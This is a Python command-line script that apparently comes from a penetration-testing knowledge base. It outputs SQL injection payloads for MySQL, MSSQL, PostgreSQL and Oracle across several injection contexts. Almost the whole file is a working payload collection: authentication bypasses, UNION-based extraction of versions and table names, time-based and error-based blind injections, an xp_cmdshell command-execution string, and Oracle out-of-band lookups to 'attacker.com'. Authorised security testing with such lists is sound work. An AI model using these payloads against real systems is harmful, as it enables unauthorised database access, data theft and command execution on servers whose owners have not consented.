#!/usr/bin/env python3
"""
SQL Injection Payload Generator

Description:
    Generates context-aware SQL injection payloads for different database
    types (MySQL, MSSQL, PostgreSQL, Oracle) and injection contexts
    (string, numeric, ORDER BY, LIKE, INSERT). Outputs payloads for
    manual testing with Burp Suite or other proxy tools.

Usage:
    python sqli-payload-generator.py --dbms mysql --context string
    python sqli-payload-generator.py --dbms mssql --context numeric --output payloads.txt
    python sqli-payload-generator.py --dbms all --context all

Related KB Article:
    webapp-kb/07-injection/sql-injection-payloads.md
"""

import argparse
import sys

# Payload templates organized by context and DBMS
PAYLOADS = {
    "string": {
        "mysql": [
            "' OR '1'='1",
            "' OR '1'='1'-- -",
            "' UNION SELECT NULL,NULL,NULL-- -",
            "' UNION SELECT @@version,NULL,NULL-- -",
            "' AND SUBSTRING(@@version,1,1)='5'-- -",
            "' AND (SELECT COUNT(*) FROM information_schema.tables)>0-- -",
            "' ORDER BY 1-- -",
            "' AND SLEEP(5)-- -",
            "' AND IF(1=1,SLEEP(5),0)-- -",
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version)))-- -",
        ],
        "mssql": [
            "' OR '1'='1",
            "' OR '1'='1'--",
            "' UNION SELECT NULL,NULL,NULL--",
            "' UNION SELECT @@version,NULL,NULL--",
            "'; WAITFOR DELAY '0:0:5'--",
            "' AND 1=CONVERT(int,(SELECT DB_NAME()))--",
            "'; EXEC xp_cmdshell('whoami')--",
            "' AND EXISTS(SELECT * FROM sysobjects)--",
        ],
        "postgres": [
            "' OR '1'='1",
            "' OR '1'='1'--",
            "' UNION SELECT NULL,NULL,NULL--",
            "' UNION SELECT version(),NULL,NULL--",
            "'; SELECT pg_sleep(5)--",
            "' AND (SELECT COUNT(*) FROM pg_tables)>0--",
            "' AND 1=CAST((SELECT version()) AS int)--",
        ],
        "oracle": [
            "' OR '1'='1",
            "' OR '1'='1'--",
            "' UNION SELECT NULL,NULL FROM dual--",
            "' UNION SELECT banner,NULL FROM v$version--",
            "' AND 1=UTL_INADDR.GET_HOST_ADDRESS('attacker.com')--",
            "' AND (SELECT COUNT(*) FROM all_tables)>0--",
        ],
    },
    "numeric": {
        "mysql": [
            "1 OR 1=1",
            "1 OR 1=1-- -",
            "1 UNION SELECT NULL,NULL,NULL-- -",
            "1 AND SLEEP(5)-- -",
            "1 AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(@@version,FLOOR(RAND(0)*2))x "
            "FROM information_schema.tables GROUP BY x)a)-- -",
            "-1 UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables "
            "WHERE table_schema=database()-- -",
        ],
        "mssql": [
            "1 OR 1=1",
            "1 OR 1=1--",
            "1 UNION SELECT NULL,NULL,NULL--",
            "1; WAITFOR DELAY '0:0:5'--",
            "1 AND 1=CONVERT(int,@@version)--",
        ],
        "postgres": [
            "1 OR 1=1",
            "1 OR 1=1--",
            "1 UNION SELECT NULL,NULL,NULL--",
            "1; SELECT pg_sleep(5)--",
            "1 AND 1=CAST(version() AS int)--",
        ],
        "oracle": [
            "1 OR 1=1",
            "1 UNION SELECT NULL,NULL FROM dual--",
            "1 AND 1=UTL_INADDR.GET_HOST_ADDRESS('attacker.com')--",
        ],
    },
    "order_by": {
        "mysql": [
            "1,SLEEP(5)-- -",
            "(SELECT 1 FROM(SELECT COUNT(*),CONCAT(@@version,FLOOR(RAND(0)*2))x "
            "FROM information_schema.tables GROUP BY x)a)-- -",
            "IF(1=1,1,(SELECT 1 FROM information_schema.tables))-- -",
            "1,(SELECT 1 FROM dual WHERE 1=1 UNION SELECT 2 FROM dual WHERE 1=0)-- -",
        ],
        "mssql": [
            "1;WAITFOR DELAY '0:0:5'--",
            "(CASE WHEN (1=1) THEN 1 ELSE 1/0 END)--",
        ],
        "postgres": [
            "1;SELECT pg_sleep(5)--",
            "(CASE WHEN (1=1) THEN 1 ELSE 1/0 END)--",
        ],
        "oracle": [
            "(CASE WHEN (1=1) THEN 1 ELSE 1/0 END)--",
        ],
    },
    "like": {
        "mysql": [
            "%' OR '1'='1'-- -",
            "%' UNION SELECT NULL,NULL,NULL-- -",
            "%' AND SLEEP(5)-- -",
        ],
        "mssql": [
            "%' OR '1'='1'--",
            "%' UNION SELECT NULL,NULL,NULL--",
        ],
        "postgres": [
            "%' OR '1'='1'--",
            "%' UNION SELECT NULL,NULL,NULL--",
        ],
        "oracle": [
            "%' OR '1'='1'--",
            "%' UNION SELECT NULL,NULL FROM dual--",
        ],
    },
    "insert": {
        "mysql": [
            "1, (SELECT @@version))-- -",
            "1, EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version))))-- -",
        ],
        "mssql": [
            "1, (SELECT @@version))--",
            "1); WAITFOR DELAY '0:0:5'--",
        ],
        "postgres": [
            "1, (SELECT version()))--",
            "1); SELECT pg_sleep(5)--",
        ],
        "oracle": [
            "1, (SELECT banner FROM v$version WHERE ROWNUM=1))--",
        ],
    },
}


def generate_payloads(dbms_list, context_list):
    """Generate payloads for specified DBMS types and contexts.

    Args:
        dbms_list: List of DBMS names
        context_list: List of injection context names

    Yields:
        Tuples of (context, dbms, payload)
    """
    for context in context_list:
        if context not in PAYLOADS:
            print("[!] Unknown context: %s" % context, file=sys.stderr)
            continue
        for dbms in dbms_list:
            if dbms not in PAYLOADS[context]:
                continue
            for payload in PAYLOADS[context][dbms]:
                yield (context, dbms, payload)


def main():
    parser = argparse.ArgumentParser(
        description="Context-Aware SQL Injection Payload Generator"
    )
    parser.add_argument("--dbms", default="all",
                        help="Target DBMS: mysql, mssql, postgres, oracle, or all")
    parser.add_argument("--context", default="all",
                        help="Injection context: string, numeric, order_by, like, insert, or all")
    parser.add_argument("-o", "--output", default=None,
                        help="Output file path (default: stdout)")
    parser.add_argument("--numbered", action="store_true",
                        help="Number each payload line")

    args = parser.parse_args()

    all_dbms = ["mysql", "mssql", "postgres", "oracle"]
    all_contexts = list(PAYLOADS.keys())

    dbms_list = all_dbms if args.dbms == "all" else [args.dbms]
    context_list = all_contexts if args.context == "all" else [args.context]

    output = open(args.output, "w") if args.output else sys.stdout
    count = 0

    try:
        current_section = None
        for context, dbms, payload in generate_payloads(dbms_list, context_list):
            section = "[%s / %s]" % (context.upper(), dbms.upper())
            if section != current_section:
                output.write("\n# %s\n" % section)
                current_section = section
            count += 1
            prefix = "%03d: " % count if args.numbered else ""
            output.write("%s%s\n" % (prefix, payload))
    finally:
        if args.output:
            output.close()

    print("\n[+] Generated %d payloads" % count, file=sys.stderr)


if __name__ == "__main__":
    main()
